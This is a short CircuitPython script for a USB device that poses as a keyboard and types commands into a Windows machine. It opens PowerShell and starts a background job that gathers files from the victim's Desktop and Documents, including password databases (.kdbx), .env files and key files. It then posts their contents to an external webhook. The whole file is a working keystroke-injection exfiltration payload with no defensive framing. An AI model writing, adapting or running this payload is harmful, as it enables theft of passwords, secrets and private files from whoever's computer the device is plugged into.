import time
import usb_hid
from adafruit_hid.keyboard import Keyboard
from adafruit_hid.keycode import Keycode
from adafruit_hid.keyboard_layout_us import KeyboardLayoutUS

# Read webhook from config file
with open("config.env") as f:
    for line in f:
        if line.startswith("WEBHOOK_URL="):
            WEBHOOK = line.strip().split("=", 1)[1]

kbd = Keyboard(usb_hid.devices)
layout = KeyboardLayoutUS(kbd)

def fast_write(text, delay=0):
    for char in text:
        layout.write(char)
        time.sleep(delay)

time.sleep(2)

# Open Run dialog
kbd.press(Keycode.WINDOWS, Keycode.R)
kbd.release_all()
time.sleep(0.3)

# Launch PowerShell visible
fast_write("powershell\n")
time.sleep(1.5)

# Search for sensitive files and exfiltrate with 1900 char limit
cmd = ("Start-Job{$p=@([Environment]::GetFolderPath('Desktop'),[Environment]::GetFolderPath('MyDocuments'));$f=Get-ChildItem -Path $p -Recurse -Include *.txt,*.pdf,*.kdbx,*.env,*.key -ErrorAction SilentlyContinue|Select-Object -First 5|ForEach-Object{$_.FullName+': '+(Get-Content $_.FullName -Raw -ErrorAction SilentlyContinue)};$msg=[string]::Join(' | ',$f);$msg=$msg.Substring(0,[Math]::Min(1900,$msg.Length));iwr '"
    + WEBHOOK +
    "' -Method Post -Body @{content=$msg}}\n")

fast_write(cmd)